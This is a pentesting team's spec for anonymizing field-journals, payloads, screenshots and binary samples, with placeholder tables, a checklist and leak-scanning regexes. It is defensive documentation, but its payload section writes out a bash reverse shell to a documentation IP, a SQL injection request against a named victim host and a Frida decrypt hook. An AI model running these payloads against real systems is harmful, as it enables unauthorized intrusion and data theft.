# Field-Journal Sanitization Spec

> When writing field-journals, submitting PRs, sharing payloads, or publishing reports externally, sanitization is **mandatory**. The placeholder spec below is borrowed from the anonymization protocol of the PentAGI multi-agent system, with the goal: **preserve reusable value while not exposing the real target**.

## Placeholder table

### Network and hosts

| Type | Placeholder | Applicable scenario |
|------|-------|---------|
| Target IP | `{target_ip}` | Pentest target host |
| Victim IP | `{victim_ip}` | Next hop in internal lateral movement |
| Remote host | `{remote_host}` | Generic remote address |
| Server IP | `{server_ip}` | C2 / relay / public callback |
| Callback domain | `{callback_domain}` | OOB / reverse shell |
| Target domain | `{target_domain}` | Web / email target |
| Victim domain | `{victim_domain}` | Internal domain |
| Custom port | `{port}` | Non-standard ports |
| Standard port | Keep original | 80 / 443 / 22 / 445 / 3389 etc. are kept for reusability |

### Credentials and keys

| Type | Placeholder |
|------|-------|
| Username | `{username}` |
| Password | `{password}` |
| Hash | `{hash}` |
| Session token | `{token}` |
| API key | `{api_key}` |
| Cookie | `{cookie}` |
| Bearer | `{bearer_token}` |

### URLs and endpoints

| Type | Placeholder |
|------|-------|
| Generic URL | `{url}` |
| API endpoint | `{api_endpoint}` |
| Callback URL | `{callback_url}` |
| Upload point | `{upload_endpoint}` |
| Login interface | `{login_endpoint}` |

### Paths

| Type | Placeholder |
|------|-------|
| Install directory | `{install_dir}` |
| Config file | `{config_path}` |
| Web root | `{webroot}` |
| Upload directory | `{upload_dir}` |
| Log path | `{log_path}` |

### Business identifiers

| Type | Placeholder |
|------|-------|
| Real name | `{user_name}` |
| Email | `{user_email}` |
| Phone number | `{phone}` |
| Employee ID | `{employee_id}` |
| Order ID | `{order_id}` |
| UUID | `{uuid}` |

## What not to sanitize

To preserve the reusability of the experience, do **not** replace the following:

- CVE IDs (`CVE-2024-1234`)
- Tool names and versions (`sqlmap 1.7.10`)
- Standard ports (80 / 443 / 445 / 1433 / 3306 etc.)
- Public OS versions (`Windows Server 2019`, `Ubuntu 22.04`)
- Generic payload templates (`<script>alert(1)</script>`, `' OR 1=1--`)
- Library and function names (`OpenSSL`, `memcpy`, `strncpy`)
- Protocol and field names (`Kerberos AS-REQ`, `LDAP bind`)

## Context preservation principle

When replacing, **preserve the semantic structure** so others can still tell what it is:

```python
# ❌ Everything replaced with X; semantics lost
target = "X"
url = "X/X"

# ❌ Replacement too generic
target = "{target}"
url = "{url}"

# ✅ Context preserved
target_ip = "{target_ip}"           # 192.168.10.50
target_url = "{target_url}/admin"   # https://corp.example.com/admin
admin_token = "{admin_session_token}"  # eyJhbGciOi...
```

## Payload sanitization

### Web payload

```
Original: GET /api/v2/users/8821/orders?id=1' OR 1=1-- HTTP/1.1
      Host: shop.victim-corp.cn
      Cookie: PHPSESSID=abcdef123456

Sanitized: GET /api/v2/users/{user_id}/orders?id=1' OR 1=1-- HTTP/1.1
      Host: {target_domain}
      Cookie: PHPSESSID={session_id}
```

### Shell payload

```bash
# Original
bash -c 'bash -i >& /dev/tcp/198.51.100.10/4444 0>&1'

# Sanitized
bash -c 'bash -i >& /dev/tcp/{callback_ip}/{callback_port} 0>&1'
```

### Frida hook script

```javascript
// Original
Java.use("com.victim.app.Crypto").decrypt.implementation = function(s) {
    var result = this.decrypt("AAAAAAAAAAAAAAAAAAAAAA==");
    ...
};

// Sanitized
Java.use("{target_package}.Crypto").decrypt.implementation = function(s) {
    var result = this.decrypt("{sample_ciphertext}");
    ...
};
```

## Binary sample sanitization

### Hashes

Record the sha256 only; **do not attach the original file**. If a sample must be shared:

- Upload to VirusTotal or MalwareBazaar public sample libraries
- Link to the same-hash sample someone else has already analyzed

### Strings and symbols

```c
// Original
char *secret = "Bearer eyJhbGciOiJIUzI1NiJ9...";
const char *api = "https://api.target-corp.com/v3/auth";

// Sanitized
char *secret = "Bearer {hardcoded_jwt}";
const char *api = "{api_endpoint}";
```

## Screenshot sanitization

- Mask with mosaic or solid black: usernames, emails, phone numbers, order IDs, names
- In the URL bar show only the domain structure (keep the path, mask the host), or replace everything
- Keep the first two octets of internal IP ranges: `10.0.x.x` rather than `10.0.10.50`
- Image elements identifying the enterprise (logo / watermark) must be masked

## CTF scenario special case

CTF challenge statements, target hostnames, and flag formats are **usually not sensitive** (the target is a public challenge), but:

- Self-deployed private labs must be treated like a real environment
- Flags must not be published before the competition ends
- Do not copy someone else's unpublished solution straight into a field-journal

## Automated detection script

After writing a field-journal, run the regexes below to find missed sanitization:

```powershell
# Windows PowerShell
$file = "field-journal/2026-05-15_xxx.md"
$content = Get-Content $file -Raw

# Public IPv4
[regex]::Matches($content, "\b(?!10\.)(?!127\.)(?!172\.(1[6-9]|2[0-9]|3[01])\.)(?!192\.168\.)\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b") | ForEach-Object { Write-Host "Public IP: $($_.Value)" }

# Email
[regex]::Matches($content, "[\w\.\-]+@[\w\.\-]+\.\w+") | ForEach-Object { Write-Host "Email: $($_.Value)" }

# Mainland China mobile number
[regex]::Matches($content, "\b1[3-9]\d{9}\b") | ForEach-Object { Write-Host "Phone: $($_.Value)" }

# JWT
[regex]::Matches($content, "eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}") | ForEach-Object { Write-Host "JWT: $($_.Value)" }
```

```bash
# Bash / Linux equivalent
grep -nE '\b(?!10\.|127\.|172\.(1[6-9]|2[0-9]|3[01])\.|192\.168\.)\d{1,3}(\.\d{1,3}){3}\b' file.md
grep -nE '[\w\.\-]+@[\w\.\-]+\.\w+' file.md
grep -nE '\b1[3-9][0-9]{9}\b' file.md
```

Wrapped as `skills/scripts/scan-leaks.ps1` (PowerShell, PS 5.1 / pwsh compatible); run before every commit:
```powershell
powershell -File skills/scripts/scan-leaks.ps1 -Path skills/field-journal
```
CI (the `leak-scan` job in ci.yml) is already wired to this script and fails directly on unsanitized information.

## Reverse direction: reading someone else's sanitized docs

When reading others' field-journals / writeups and encountering placeholders like `{target_ip}`, **do not replace them with real values from your own environment and then commit**; just leave the placeholders unchanged.

## Field-Journal mandatory checklist

Before committing a field-journal, check against this checklist:

```
□ No public IPs (except CDN / public services)
□ No real domains (except example domains such as example.com)
□ No real credentials / tokens / hashes (replaced with {placeholder})
□ No names / employee IDs / emails leaked in screenshots
□ No sample file itself (keep only the sha256)
□ All JWT / OAuth codes / API keys replaced
□ Internal IP ranges blurred to the first two octets (10.0.x.x)
□ Target parameters in payloads replaced with generic placeholders
□ Cookies and session ids replaced
```

Add this checklist directly to the end of `field-journal/_template.md`.
